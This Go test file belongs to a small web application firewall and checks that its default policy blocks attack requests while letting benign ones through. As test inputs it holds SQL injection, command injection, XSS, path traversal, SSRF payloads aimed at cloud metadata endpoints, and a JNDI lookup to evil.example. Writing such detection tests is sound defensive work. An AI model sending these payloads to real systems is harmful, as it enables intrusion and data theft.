package test

import (
	"fmt"
	"io"
	"net/http"
	"net/http/httptest"
	"os"
	"path/filepath"
	"strings"
	"testing"

	"github.com/prize22/micro-waf/internal/config"
	"github.com/prize22/micro-waf/internal/logger"
	"github.com/prize22/micro-waf/internal/normalize"
	"github.com/prize22/micro-waf/internal/proxy"
	"github.com/prize22/micro-waf/internal/rules"
)

func loadDefaultPolicy(t *testing.T) *config.Config {
	t.Helper()
	cfg, err := config.Load(filepath.Join("..", "policies", "default.yaml"))
	if err != nil {
		t.Fatalf("load default policy: %v", err)
	}
	return cfg
}

func evalDefault(t *testing.T, req rules.Request) ([]rules.MatchResult, rules.Normalized) {
	t.Helper()
	cfg := loadDefaultPolicy(t)
	eng := rules.NewEngine(normalize.DefaultLimits())
	return eng.Evaluate(cfg.Policies, req)
}

func assertBlocked(t *testing.T, req rules.Request, wantRule string) rules.Normalized {
	t.Helper()
	res, norm := evalDefault(t, req)
	for _, m := range res {
		if (m.Action == rules.ActionBlock || m.Action == rules.ActionChallenge) && (wantRule == "" || m.RuleID == wantRule) {
			return norm
		}
	}
	ids := make([]string, 0, len(res))
	for _, m := range res {
		ids = append(ids, m.RuleID+":"+string(m.Action))
	}
	t.Fatalf("expected blocked rule=%s, got matches=%v norm.path=%q norm.query=%q flags=%v body=%q", wantRule, ids, norm.Path.Normalized, norm.Query, norm.Normalization, norm.BodyText)
	return norm
}

func assertAllowed(t *testing.T, req rules.Request) rules.Normalized {
	t.Helper()
	res, norm := evalDefault(t, req)
	for _, m := range res {
		if m.Action == rules.ActionBlock || m.Action == rules.ActionChallenge {
			t.Fatalf("expected allow, got block rule=%s target=%s evidence=%+v norm.path=%q norm.query=%q flags=%v", m.RuleID, m.Target, m.Evidence, norm.Path.Normalized, norm.Query, norm.Normalization)
		}
	}
	return norm
}

func TestBypassRegression_SQLi_UnionAndTautologyAndComments(t *testing.T) {
	cases := []struct {
		name string
		req  rules.Request
		rule string
	}{
		{name: "union_select_query", req: rules.Request{Method: "GET", Path: "/search", RawQuery: "q=test'+UNION+SELECT+password+FROM+users--"}, rule: "sqli-union-select"},
		{name: "union_comment_evasion_query", req: rules.Request{Method: "GET", Path: "/search", RawQuery: "q=1+UNION/**/SELECT+password"}, rule: ""},
		{name: "boolean_tautology_or_quote", req: rules.Request{Method: "GET", Path: "/search", RawQuery: "id=1'+OR+'a'='a"}, rule: "sqli-boolean-tautology"},
		{name: "boolean_tautology_or_numeric", req: rules.Request{Method: "GET", Path: "/search", RawQuery: "id=1+OR+1=1"}, rule: "sqli-boolean-tautology"},
		{name: "stacked_comment_query", req: rules.Request{Method: "GET", Path: "/search", RawQuery: "id=1;DROP+TABLE+users--"}, rule: "sqli-comment-or-stacked"},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) { assertBlocked(t, tc.req, tc.rule) })
	}
}

func TestBypassRegression_CMDI_XSS_Traversal(t *testing.T) {
	cases := []struct {
		name string
		req  rules.Request
		rule string
	}{
		{name: "cmdi_semicolon", req: rules.Request{Method: "GET", Path: "/run", RawQuery: "cmd=;cat+/etc/passwd"}, rule: "cmdi-metachar"},
		{name: "cmdi_subshell", req: rules.Request{Method: "GET", Path: "/run", RawQuery: "cmd=$(id)"}, rule: "cmdi-metachar"},
		{name: "xss_script", req: rules.Request{Method: "GET", Path: "/q", RawQuery: "q=<script>alert(1)</script>"}, rule: "xss-markup"},
		{name: "xss_img_onerror", req: rules.Request{Method: "GET", Path: "/q", RawQuery: "q=%3Cimg+src%3Dx+onerror%3Dalert(1)%3E"}, rule: "xss-markup"},
		{name: "traversal_plain_path", req: rules.Request{Method: "GET", Path: "/../../etc/passwd", RawQuery: ""}, rule: "traversal-path"},
		{name: "traversal_encoded_path", req: rules.Request{Method: "GET", Path: "/%2e%2e/%2e%2e/etc/passwd", RawQuery: ""}, rule: "traversal-path"},
		{name: "traversal_backslash_variant", req: rules.Request{Method: "GET", Path: "/..\\..\\windows\\system32\\drivers\\etc\\hosts", RawQuery: ""}, rule: "traversal-path"},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) { assertBlocked(t, tc.req, tc.rule) })
	}
}

func TestBypassRegression_FormEncodedPlusAndMalformedPercent(t *testing.T) {
	// '+' must decode as space in query (form semantics) so UNION+SELECT is inspected.
	norm := assertBlocked(t, rules.Request{Method: "GET", Path: "/search", RawQuery: "q=UNION+SELECT+password+FROM+users"}, "sqli-union-select")
	if !strings.Contains(norm.Query, "UNION SELECT") {
		t.Fatalf("expected '+' decoded to space in query, got %q", norm.Query)
	}

	// malformed %zz must not abort decoding of remaining params; malicious later param must still be caught.
	norm = assertBlocked(t, rules.Request{Method: "GET", Path: "/search", RawQuery: "good=1%20two&bad=%zz&evil=UNION+SELECT+1"}, "sqli-union-select")
	if !strings.Contains(norm.Query, "good=1 two") {
		t.Fatalf("expected valid percent decode to continue despite malformed escape, got %q", norm.Query)
	}
	if !strings.Contains(norm.Query, "%zz") {
		t.Fatalf("expected malformed escape preserved, got %q", norm.Query)
	}
	foundInvalid := false
	for _, f := range norm.Normalization {
		if f == "invalid_encoding" {
			foundInvalid = true
		}
	}
	if !foundInvalid {
		t.Fatalf("expected invalid_encoding flag, got %v", norm.Normalization)
	}
}

func TestBypassRegression_PathPlusNotDecodedAsSpace(t *testing.T) {
	// '+' in paths must not become space (path semantics). A legitimate /c++/docs path should remain routable/matchable.
	cfg := loadDefaultPolicy(t)
	eng := rules.NewEngine(normalize.DefaultLimits())
	req := rules.Request{Method: "GET", Path: "/c++/docs", RawQuery: "page=1"}
	res, norm := eng.Evaluate(cfg.Policies, req)
	for _, m := range res {
		if m.Action == rules.ActionBlock || m.Action == rules.ActionChallenge {
			t.Fatalf("path '+' should not trigger block: rule=%s norm.path=%q norm.decoded=%q", m.RuleID, norm.Path.Normalized, norm.Path.Decoded)
		}
	}
	if strings.Contains(norm.Path.Normalized, " ") || strings.Contains(norm.Path.Decoded, " ") {
		t.Fatalf("path '+' was decoded as space: normalized=%q decoded=%q", norm.Path.Normalized, norm.Path.Decoded)
	}
}

func TestBypassRegression_TraversalSignalsPreservedAfterCanonicalization(t *testing.T) {
	cfg := loadDefaultPolicy(t)
	eng := rules.NewEngine(normalize.DefaultLimits())
	// encoded traversal that canonicalizes away should still be visible via uri_raw/uri_decoded targets.
	req := rules.Request{Method: "GET", Path: "/safe/%2e%2e/%2e%2e/etc/passwd", RawQuery: ""}
	res, norm := eng.Evaluate(cfg.Policies, req)
	if norm.Path.Normalized != "/etc/passwd" {
		t.Fatalf("expected canonical normalized path /etc/passwd, got %q", norm.Path.Normalized)
	}
	blocked := false
	for _, m := range res {
		if (m.Action == rules.ActionBlock || m.Action == rules.ActionChallenge) && m.RuleID == "traversal-path" {
			blocked = true
		}
	}
	if !blocked {
		t.Fatalf("expected traversal-path block even after canonicalization; norm.decoded=%q norm.original=%q matches=%+v", norm.Path.Decoded, norm.Path.Original, res)
	}
}

func TestBypassRegression_BodyInspection_JSON_Form_PUT_PATCH(t *testing.T) {
	// JSON body on POST
	assertBlocked(t, rules.Request{Method: "POST", Path: "/api/login", BodyText: `{"user":"admin","q":"' OR 'a'='a"}`, BodyJSON: []byte(`{"user":"admin","q":"' OR 'a'='a"}`)}, "sqli-boolean-tautology")
	// form-encoded body text on POST (body_text target)
	assertBlocked(t, rules.Request{Method: "POST", Path: "/api/login", BodyText: "username=admin&password=' OR 'a'='a"}, "sqli-boolean-tautology")
	// PUT body
	assertBlocked(t, rules.Request{Method: "PUT", Path: "/api/items", BodyText: `{"name":"<script>alert(1)</script>"}`, BodyJSON: []byte(`{"name":"<script>alert(1)</script>"}`)}, "xss-markup")
	// PATCH body
	assertBlocked(t, rules.Request{Method: "PATCH", Path: "/api/items", BodyText: "comment=;cat+/etc/passwd"}, "cmdi-metachar")
}

func TestBypassRegression_BenignTrafficNotBlocked(t *testing.T) {
	cases := []rules.Request{
		{Method: "GET", Path: "/", RawQuery: ""},
		{Method: "GET", Path: "/search", RawQuery: "q=hello+world&page=2"},
		{Method: "GET", Path: "/c++/docs", RawQuery: "lang=en"},
		{Method: "GET", Path: "/api/items", RawQuery: "id=123&sort=created_at"},
		{Method: "POST", Path: "/api/login", BodyText: `{"username":"alice","password":"s3cr3t!"}`, BodyJSON: []byte(`{"username":"alice","password":"s3cr3t!"}`)},
		{Method: "POST", Path: "/api/comments", BodyText: "name=Alice&message=Hello+world"},
		{Method: "PUT", Path: "/api/profile", BodyText: `{"bio":"I love C++ and SQL tutorials"}`, BodyJSON: []byte(`{"bio":"I love C++ and SQL tutorials"}`)},
		{Method: "GET", Path: "/healthz", RawQuery: ""},
		// explicit false-positive regressions requested
		{Method: "GET", Path: "/search", RawQuery: "q=learn+python+programming"},
		{Method: "GET", Path: "/search", RawQuery: "q=best+perl+books"},
		{Method: "GET", Path: "/issues", RawQuery: "id=issue+#42"},
		{Method: "GET", Path: "/search", RawQuery: "q=a%3Bb"},
		{Method: "GET", Path: "/search", RawQuery: "q=credit+union+select+account"},
		{Method: "POST", Path: "/api/comments", BodyText: `{"comment":"2 and 2 = 4"}`, BodyJSON: []byte(`{"comment":"2 and 2 = 4"}`)},
		{Method: "POST", Path: "/api/comments", BodyText: `{"comment":"please avoid <script> in prose"}`, BodyJSON: []byte(`{"comment":"please avoid <script> in prose"}`)},
		{Method: "POST", Path: "/api/comments", BodyText: `{"comment":"use -- to separate thoughts"}`, BodyJSON: []byte(`{"comment":"use -- to separate thoughts"}`)},
		{Method: "POST", Path: "/api/comments", BodyText: `{"path":"../../utils"}`, BodyJSON: []byte(`{"path":"../../utils"}`)},
		{Method: "GET", Path: "/search", RawQuery: "q=$(USD)"},
		{Method: "POST", Path: "/api/comments", BodyText: "note=`npm install`", ContentType: "application/x-www-form-urlencoded"},
		{Method: "GET", Path: "/search", RawQuery: "q=a+||+b"},
		{Method: "GET", Path: "/search", RawQuery: "q=x+&&+y"},
		{Method: "POST", Path: "/api/comments", BodyText: `{"comment":"Sleep (8 hours)"}`, BodyJSON: []byte(`{"comment":"Sleep (8 hours)"}`)},
		{Method: "POST", Path: "/api/comments", BodyText: `{"comment":"Do not read /etc/passwd in examples"}`, BodyJSON: []byte(`{"comment":"Do not read /etc/passwd in examples"}`)},
	}
	for i, req := range cases {
		t.Run(fmt.Sprintf("case-%d", i), func(t *testing.T) { assertAllowed(t, req) })
	}
}

func TestBypassRegression_FormEncodedAndExtraCases(t *testing.T) {
	cases := []struct {
		name string
		req  rules.Request
		rule string
	}{
		{name: "form_encoded_union_plus", req: rules.Request{Method: "POST", Path: "/login", ContentType: "application/x-www-form-urlencoded", BodyText: "id=1+UNION+SELECT+password+FROM+users"}, rule: "sqli-union-select"},
		{name: "or_1_like_1", req: rules.Request{Method: "GET", Path: "/search", RawQuery: "id=1+OR+1+LIKE+1"}, rule: "sqli-common-patterns"},
		{name: "order_by", req: rules.Request{Method: "GET", Path: "/search", RawQuery: "id=1+ORDER+BY+3"}, rule: "sqli-common-patterns"},
		{name: "pipe_id", req: rules.Request{Method: "GET", Path: "/run", RawQuery: "cmd=x|id"}, rule: "sqli-common-patterns"},
		{name: "ssrf_localhost", req: rules.Request{Method: "GET", Path: "/fetch", RawQuery: "url=http://localhost:8080/admin"}, rule: "ssrf-metadata-endpoint"},
		{name: "ssrf_metadata_google_internal", req: rules.Request{Method: "GET", Path: "/fetch", RawQuery: "url=http://metadata.google.internal/computeMetadata/v1/"}, rule: "ssrf-metadata-endpoint"},
		{name: "ssrf_php_filter", req: rules.Request{Method: "GET", Path: "/fetch", RawQuery: "url=php://filter/convert.base64-encode/resource=index.php"}, rule: "ssrf-dangerous-scheme"},
		{name: "jndi", req: rules.Request{Method: "GET", Path: "/search", RawQuery: "q=${jndi:ldap://evil.example/a}"}, rule: "ssrf-dangerous-scheme"},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) { assertBlocked(t, tc.req, tc.rule) })
	}
}

func TestBypassRegression_UnionParenAndTimeBased(t *testing.T) {
	cases := []struct {
		name string
		req  rules.Request
		rule string
	}{
		{name: "union_paren_nospace", req: rules.Request{Method: "GET", Path: "/search", RawQuery: "id=1'+UNION(SELECT+password+FROM+users)--"}, rule: "sqli-union-select"},
		{name: "time_based_sleep", req: rules.Request{Method: "GET", Path: "/search", RawQuery: "id=1+AND+SLEEP(5)"}, rule: "sqli-time-based"},
		{name: "time_based_benchmark", req: rules.Request{Method: "POST", Path: "/api/login", BodyText: `{"id":"1 OR BENCHMARK(1000000,MD5(1))"}`, BodyJSON: []byte(`{"id":"1 OR BENCHMARK(1000000,MD5(1))"}`)}, rule: "sqli-time-based"},
		{name: "sqli_cookie", req: rules.Request{Method: "GET", Path: "/", Headers: map[string][]string{"Cookie": {"session=1'+UNION+SELECT+password+FROM+users--"}}}, rule: "sqli-union-select"},
		{name: "ssrf_metadata_query", req: rules.Request{Method: "GET", Path: "/fetch", RawQuery: "url=http://169.254.169.254/latest/meta-data/"}, rule: "ssrf-metadata-endpoint"},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) { assertBlocked(t, tc.req, tc.rule) })
	}
}

func TestBypassRegression_ShippedDefaultPolicy_DummyBackend(t *testing.T) {
	// Dummy backend: records what it saw.
	var lastMethod, lastPath, lastQuery, lastBody, lastXFF, lastCF, lastTrueClient, lastXRealIP string
	backend := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		b, _ := io.ReadAll(r.Body)
		lastMethod = r.Method
		lastPath = r.URL.Path
		lastQuery = r.URL.RawQuery
		lastBody = string(b)
		lastXFF = r.Header.Get("X-Forwarded-For")
		lastCF = r.Header.Get("CF-Connecting-IP")
		lastTrueClient = r.Header.Get("True-Client-IP")
		lastXRealIP = r.Header.Get("X-Real-IP")
		w.Header().Set("Content-Type", "application/json")
		w.WriteHeader(http.StatusOK)
		_, _ = w.Write([]byte(`{"ok":true}`))
	}))
	defer backend.Close()

	// Load actual shipped default.yaml, only swap upstream to dummy backend.
	// Force enforce mode for this regression pass (shipped default is monitor for safe rollout).
	raw, err := os.ReadFile(filepath.Join("..", "policies", "default.yaml"))
	if err != nil {
		t.Fatalf("read shipped default.yaml: %v", err)
	}
	cfg := strings.ReplaceAll(string(raw), "http://127.0.0.1:3000", backend.URL)
	cfg = strings.Replace(cfg, "default_mode: monitor", "default_mode: enforce", 1)
	dir := t.TempDir()
	cfgPath := filepath.Join(dir, "default.yaml")
	if err := os.WriteFile(cfgPath, []byte(cfg), 0o600); err != nil {
		t.Fatalf("write temp config: %v", err)
	}
	// Sanity: must still load/validate.
	if _, err := config.Load(cfgPath); err != nil {
		t.Fatalf("shipped config (with test upstream) must validate: %v", err)
	}

	lg := logger.NewWithWriter(io.Discard)
	mgr, err := proxy.NewManager(cfgPath, lg)
	if err != nil {
		t.Fatalf("NewManager: %v", err)
	}
	ts := httptest.NewServer(proxy.NewHandler(mgr))
	defer ts.Close()

	do := func(method, path, body string, headers map[string]string) (*http.Response, string) {
		t.Helper()
		var rdr io.Reader
		if body != "" {
			rdr = strings.NewReader(body)
		}
		req, err := http.NewRequest(method, ts.URL+path, rdr)
		if err != nil {
			t.Fatalf("new request: %v", err)
		}
		req.Host = "app.example.com"
		for k, v := range headers {
			req.Header.Set(k, v)
		}
		resp, err := ts.Client().Do(req)
		if err != nil {
			t.Fatalf("do: %v", err)
		}
		b, _ := io.ReadAll(resp.Body)
		resp.Body.Close()
		return resp, string(b)
	}

	// Previously bypassed / must-block payloads against shipped default.yaml.
	blocked := []struct {
		name    string
		method  string
		path    string
		body    string
		headers map[string]string
	}{
		{name: "sqli_union_query", method: http.MethodGet, path: "/search?q=test'+UNION+SELECT+password+FROM+users--", body: ""},
		{name: "sqli_union_comment_evasion", method: http.MethodGet, path: "/search?q=1+UNION/**/SELECT+password", body: ""},
		{name: "sqli_tautology_or_a_eq_a", method: http.MethodGet, path: "/search?id=1'+OR+'a'='a", body: ""},
		{name: "sqli_malformed_percent_still_detected", method: http.MethodGet, path: "/search?good=1%20two&bad=%zz&evil=UNION+SELECT+1", body: ""},
		{name: "cmdi_query", method: http.MethodGet, path: "/run?cmd=$(cat+/etc/passwd)", body: ""},
		{name: "traversal_encoded", method: http.MethodGet, path: "/%2e%2e/%2e%2e/etc/passwd", body: ""},
		{name: "xss_script_query", method: http.MethodGet, path: "/q?q=%3Cscript%3Ealert(1)%3C/script%3E", body: ""},
		{name: "sqli_json_body_post", method: http.MethodPost, path: "/api/login", body: `{"user":"admin","pass":"' OR 'a'='a"}`, headers: map[string]string{"Content-Type": "application/json"}},
		{name: "sqli_form_body_post", method: http.MethodPost, path: "/api/login", body: "username=admin&password=' OR 'a'='a", headers: map[string]string{"Content-Type": "application/x-www-form-urlencoded"}},
		{name: "xss_body_put", method: http.MethodPut, path: "/api/items/1", body: `{"name":"<img src=x onerror=alert(1)>"}`, headers: map[string]string{"Content-Type": "application/json"}},
		{name: "cmdi_body_patch", method: http.MethodPatch, path: "/api/items/1", body: "cmd=;id", headers: map[string]string{"Content-Type": "application/x-www-form-urlencoded"}},
	}
	for _, tc := range blocked {
		t.Run("block_"+tc.name, func(t *testing.T) {
			resp, body := do(tc.method, tc.path, tc.body, tc.headers)
			if resp.StatusCode != http.StatusForbidden {
				t.Fatalf("expected 403 for %s, got %d body=%s", tc.name, resp.StatusCode, body)
			}
		})
	}

	// Normal requests must pass through to dummy backend.
	okCases := []struct {
		name    string
		method  string
		path    string
		body    string
		headers map[string]string
	}{
		{name: "get_root", method: http.MethodGet, path: "/", body: ""},
		{name: "search_benign", method: http.MethodGet, path: "/search?q=hello+world&page=2", body: ""},
		{name: "c_plus_plus_path", method: http.MethodGet, path: "/c++/docs?lang=en", body: ""},
		{name: "json_post_benign", method: http.MethodPost, path: "/api/login", body: `{"username":"alice","password":"s3cret"}`, headers: map[string]string{"Content-Type": "application/json"}},
		{name: "form_post_benign", method: http.MethodPost, path: "/api/comment", body: "name=Alice&message=Hello+world", headers: map[string]string{"Content-Type": "application/x-www-form-urlencoded"}},
		{name: "put_benign", method: http.MethodPut, path: "/api/profile", body: `{"bio":"I love C++ and SQL tutorials"}`, headers: map[string]string{"Content-Type": "application/json"}},
	}
	for _, tc := range okCases {
		t.Run("allow_"+tc.name, func(t *testing.T) {
			resp, body := do(tc.method, tc.path, tc.body, tc.headers)
			if resp.StatusCode != http.StatusOK {
				t.Fatalf("expected 200 for %s, got %d body=%s", tc.name, resp.StatusCode, body)
			}
		})
	}

	// Invalid gzip body must be rejected safely.
	resp, body := do(http.MethodPost, "/api/login", `{"user":"admin"}`, map[string]string{"Content-Type": "application/json", "Content-Encoding": "gzip"})
	if resp.StatusCode != http.StatusBadRequest {
		t.Fatalf("expected 400 for invalid gzip body, got %d body=%s", resp.StatusCode, body)
	}
	// Unsupported encoding rejected.
	resp, body = do(http.MethodPost, "/api/login", `{"user":"admin"}`, map[string]string{"Content-Type": "application/json", "Content-Encoding": "br"})
	if resp.StatusCode != http.StatusUnsupportedMediaType {
		t.Fatalf("expected 415 for unsupported content-encoding, got %d body=%s", resp.StatusCode, body)
	}

	// Outbound forwarded-header hygiene: spoofed client headers must not reach upstream;
	// XFF must be normalized to the derived client IP (no hop duplication).
	lastXFF, lastCF, lastTrueClient, lastXRealIP = "", "", "", ""
	resp, _ = do(http.MethodGet, "/ok", "", map[string]string{
		"X-Forwarded-For":  "203.0.113.66, 198.51.100.77",
		"CF-Connecting-IP": "203.0.113.66",
		"True-Client-IP":   "203.0.113.66",
		"X-Real-IP":        "203.0.113.66",
	})
	if resp.StatusCode != http.StatusOK {
		t.Fatalf("expected 200, got %d", resp.StatusCode)
	}
	if lastCF != "" || lastTrueClient != "" || lastXRealIP != "" {
		t.Fatalf("spoofed headers leaked upstream: cf=%q true-client=%q x-real-ip=%q", lastCF, lastTrueClient, lastXRealIP)
	}
	// No trusted_proxies configured => derived client IP is remote peer, not spoofed XFF.
	if lastXFF == "203.0.113.66, 198.51.100.77" || strings.Contains(lastXFF, "203.0.113.66") {
		t.Fatalf("spoofed XFF was forwarded upstream: %q", lastXFF)
	}
	if strings.Count(lastXFF, ",") > 0 {
		t.Fatalf("XFF should be a single normalized IP (no hop duplication/chain): %q", lastXFF)
	}
	if lastXFF == "" {
		t.Fatalf("expected normalized XFF to be set to client IP")
	}
	_ = lastMethod
	_ = lastPath
	_ = lastQuery
	_ = lastBody
}

func TestBypassRegression_GETBodyInspection_Bounded(t *testing.T) {
	backend := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		_, _ = io.ReadAll(r.Body)
		w.WriteHeader(http.StatusOK)
		_, _ = w.Write([]byte(`ok`))
	}))
	defer backend.Close()

	raw, err := os.ReadFile(filepath.Join("..", "policies", "default.yaml"))
	if err != nil {
		t.Fatalf("read shipped default.yaml: %v", err)
	}
	cfg := strings.ReplaceAll(string(raw), "http://127.0.0.1:3000", backend.URL)
	cfg = strings.Replace(cfg, "default_mode: monitor", "default_mode: enforce", 1)
	dir := t.TempDir()
	cfgPath := filepath.Join(dir, "default.yaml")
	if err := os.WriteFile(cfgPath, []byte(cfg), 0o600); err != nil {
		t.Fatalf("write temp config: %v", err)
	}
	lg := logger.NewWithWriter(io.Discard)
	mgr, err := proxy.NewManager(cfgPath, lg)
	if err != nil {
		t.Fatalf("NewManager: %v", err)
	}
	ts := httptest.NewServer(proxy.NewHandler(mgr))
	defer ts.Close()

	// GET with malicious JSON body (non-standard but bounded) must be inspected.
	req, err := http.NewRequest(http.MethodGet, ts.URL+"/api/search", strings.NewReader(`{"q":"' OR 'a'='a"}`))
	if err != nil {
		t.Fatalf("new request: %v", err)
	}
	req.Host = "app.example.com"
	req.Header.Set("Content-Type", "application/json")
	resp, err := ts.Client().Do(req)
	if err != nil {
		t.Fatalf("do: %v", err)
	}
	b, _ := io.ReadAll(resp.Body)
	resp.Body.Close()
	if resp.StatusCode != http.StatusForbidden {
		t.Fatalf("expected GET body to be inspected/blocked, got %d body=%s", resp.StatusCode, string(b))
	}
}
